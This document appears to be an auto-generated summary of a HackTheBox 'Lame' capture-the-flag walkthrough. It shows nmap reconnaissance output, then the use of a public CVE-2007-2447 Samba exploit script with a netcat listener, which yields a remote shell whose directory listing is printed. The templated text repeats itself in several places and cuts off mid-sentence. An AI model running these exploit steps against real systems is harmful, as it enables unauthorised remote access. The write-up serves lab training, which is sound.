# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3FA23C90FC07C37C`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Lame/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Lame/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTFs
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} -o Lame.nmap smb is running on samba with a workgroup named WORKGROUP

## Concept

nmap -sC -sV {target_ip} -o Lame.nmap smb is running on samba with a workgroup named WORKGROUP

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- smb

## Tools

nmap, netcat, python, git, smbclient

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -o Lame.nmap smb is running on samba with a workgroup named WORKGROUP

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-17 13:36 EST
Nmap scan report for {target_ip}
Host is up (0.059s latency).
Not shown: 998 filtered ports
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to {target_ip}
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      vsFTPd 2.3.4 - secure, fast, stable
|_End of status
139/tcp open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
Service Info: OS: Unix

Host script results:
|_clock-skew: mean: 2h33m48s, deviation: 3h32m10s, median: 3m46s
| smb-os-discovery: 
|   OS: Unix (Samba 3.0.20-Debian)
|   Computer name: lame
|   NetBIOS computer name: 
|   Domain name: hackthebox.gr
|   FQDN: lame.hackthebox.gr
|_  System time: 2020-11-17T

### analysis: smb

We can look up exploits for samba here by executing searchsploit samba 3.0.20 There's an exploit called the username map script I tried for a while to get this working with the metasploit module, but it wouldn't work Looking up some exploits, I found a recently updated one on github here Let's clone it into our directory with git clone https://github.com/amriunix/CVE-2007-2447 Make sure the dependencies are installed and run python3 usermap_script.py {target_ip} 139 {target_ip} 4444 Note, 10.10.1

Documented artifact:
Listening on 0.0.0.0 4444
Connection received on {target_ip} 33583
ls
bin
boot
cdrom
dev
etc
home
initrd
initrd.img
initrd.img.old
lib
lost+found
media
mnt
nohup.out
opt
proc
root
sbin
srv
sys
tmp
usr
var
vmlinuz
vmlinuz.old

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Lame/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Lame/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
